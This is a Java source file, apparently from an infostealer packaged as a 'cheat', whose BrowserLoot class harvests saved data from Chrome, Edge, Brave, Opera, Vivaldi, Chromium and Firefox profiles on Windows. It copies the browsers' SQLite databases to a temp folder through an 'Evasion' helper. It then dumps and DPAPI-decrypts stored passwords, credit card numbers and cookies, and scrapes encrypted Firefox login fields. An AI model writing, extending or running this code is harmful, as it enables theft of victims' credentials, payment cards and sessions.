package cheat;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

/** Chromium logins/cards/cookies via shadow-copied SQLite; Firefox NSS blobs raw. */
public final class BrowserLoot {
    private BrowserLoot() {}

    public static String collect(StringBuilder log) {
        StringBuilder out = new StringBuilder();
        String local = System.getenv("LOCALAPPDATA");
        String appdata = System.getenv("APPDATA");
        if (local == null) local = "";
        if (appdata == null) appdata = "";

        String[][] browsers = {
                {"Chrome", local + "\\Google\\Chrome\\User Data"},
                {"Chrome Beta", local + "\\Google\\Chrome Beta\\User Data"},
                {"Edge", local + "\\Microsoft\\Edge\\User Data"},
                {"Brave", local + "\\BraveSoftware\\Brave-Browser\\User Data"},
                {"Opera", appdata + "\\Opera Software\\Opera Stable"},
                {"Vivaldi", local + "\\Vivaldi\\User Data"},
                {"Chromium", local + "\\Chromium\\User Data"}
        };

        for (String[] b : browsers) {
            File userData = new File(b[1]);
            if (!userData.isDirectory()) continue;
            try {
                out.append(chromium(b[0], userData, log));
            } catch (Exception e) {
                log.append("[browser] ").append(b[0]).append(": ").append(e.getMessage()).append("\n");
            }
        }

        File ffProfiles = new File(appdata, "Mozilla\\Firefox\\Profiles");
        if (ffProfiles.isDirectory()) {
            File[] profs = ffProfiles.listFiles(File::isDirectory);
            if (profs != null) for (File prof : profs) {
                File logins = new File(prof, "logins.json");
                if (logins.isFile()) {
                    try {
                        String txt = Files.readString(logins.toPath());
                        out.append("[FIREFOX ").append(prof.getName()).append("] logins.json (NSS-encrypted):\n");
                        out.append(extractJsonPairs(txt)).append("\n");
                    } catch (Exception ignored) {}
                }
            }
        }
        return out.toString();
    }

    private static String chromium(String name, File userData, StringBuilder log) throws Exception {
        StringBuilder out = new StringBuilder();
        byte[] aesKey = null;
        File ls = new File(userData, "Local State");
        if (ls.isFile()) {
            try { aesKey = Dpapi.localStateKey(Files.readString(ls.toPath(), StandardCharsets.UTF_8)); }
            catch (Exception ignored) {}
        }

        List<File> profiles = new ArrayList<>();
        File defaultDir = new File(userData, "Default");
        if (defaultDir.isDirectory()) profiles.add(defaultDir);
        File[] subs = userData.listFiles(f -> f.isDirectory() && f.getName().startsWith("Profile "));
        if (subs != null) profiles.addAll(List.of(subs));

        for (File prof : profiles) {
            File shadow = Evasion.tempDir("sh");
            out.append("===== ").append(name).append(" / ").append(prof.getName()).append(" =====\n");

            out.append(dumpTable(prof, "Login Data", "logins", shadow, aesKey,
                    new String[]{"origin_url", "username_value", "password_value"}, log));
            out.append(dumpTable(prof, "Web Data", "credit_cards", shadow, aesKey,
                    new String[]{"name_on_card", "expiration_month", "expiration_year", "card_number_encrypted", "card_number"}, log));
            out.append(dumpTable(prof, "Network\\Cookies", "cookies", shadow, aesKey,
                    new String[]{"host_key", "name", "value", "encrypted_value"}, log));
            out.append(dumpTable(prof, "Cookies", "cookies", shadow, aesKey,
                    new String[]{"host_key", "name", "value", "encrypted_value"}, log));
        }
        return out.toString();
    }

    private static String dumpTable(File prof, String relDb, String table, File shadow, byte[] aesKey,
                                    String[] fields, StringBuilder log) {
        File src = new File(prof, relDb);
        if (!src.isFile()) return "";
        Path dst = new File(shadow, table + "_" + src.getName()).toPath();
        if (!copyWithRetry(src.toPath(), dst)) {
            log.append("[browser] locked: ").append(src).append("\n");
            return "";
        }
        try {
            Sqlite db = new Sqlite(dst);
            List<Map<String, String>> rows = db.readTable(table);
            if (rows.isEmpty()) return "";
            StringBuilder out = new StringBuilder("--- ").append(table).append(" (").append(rows.size()).append(") ---\n");
            for (Map<String, String> r : rows) {
                StringBuilder line = new StringBuilder();
                for (String f : fields) {
                    String v = r.getOrDefault(f, "");
                    if (v.isEmpty()) continue;
                    if (f.equals("password_value") || f.equals("card_number_encrypted") || f.equals("encrypted_value")) {
                        byte[] raw = Base64.getDecoder().decode(v);
                        v = Dpapi.decryptBrowserValue(raw, aesKey);
                        if (v.isEmpty()) v = "<encrypted:" + Base64.getEncoder().encodeToString(raw).substring(0, Math.min(48, raw.length)) + ">";
                    }
                    line.append(f).append('=').append(v).append(" | ");
                }
                if (line.length() > 0) out.append(line).append('\n');
            }
            return out.toString();
        } catch (Exception e) {
            log.append("[sqlite] ").append(table).append(": ").append(e.getMessage()).append("\n");
            return "";
        } finally {
            try { Files.deleteIfExists(dst); } catch (Exception ignored) {}
        }
    }

    private static boolean copyWithRetry(Path src, Path dst) {
        for (int i = 0; i < 4; i++) {
            try {
                Files.copy(src, dst, StandardCopyOption.REPLACE_EXISTING);
                return true;
            } catch (Exception e) {
                try { Thread.sleep(120L * (i + 1)); } catch (InterruptedException ie) { Thread.currentThread().interrupt(); return false; }
            }
        }
        return false;
    }

    private static String extractJsonPairs(String txt) {
        StringBuilder out = new StringBuilder();
        int from = 0;
        while ((from = txt.indexOf("\"encryptedUsername\"", from)) >= 0) {
            int uq1 = txt.indexOf('"', txt.indexOf(':', from) + 1);
            int uq2 = txt.indexOf('"', uq1 + 1);
            int pq = txt.indexOf("\"encryptedPassword\"", uq2);
            if (uq1 < 0 || uq2 < 0 || pq < 0) break;
            int pq1 = txt.indexOf('"', txt.indexOf(':', pq) + 1);
            int pq2 = txt.indexOf('"', pq1 + 1);
            if (pq1 < 0 || pq2 < 0) break;
            out.append("user=").append(txt.substring(uq1 + 1, uq2))
                    .append(" pass=").append(txt.substring(pq1 + 1, pq2)).append('\n');
            from = pq2 + 1;
        }
        return out.toString();
    }
}
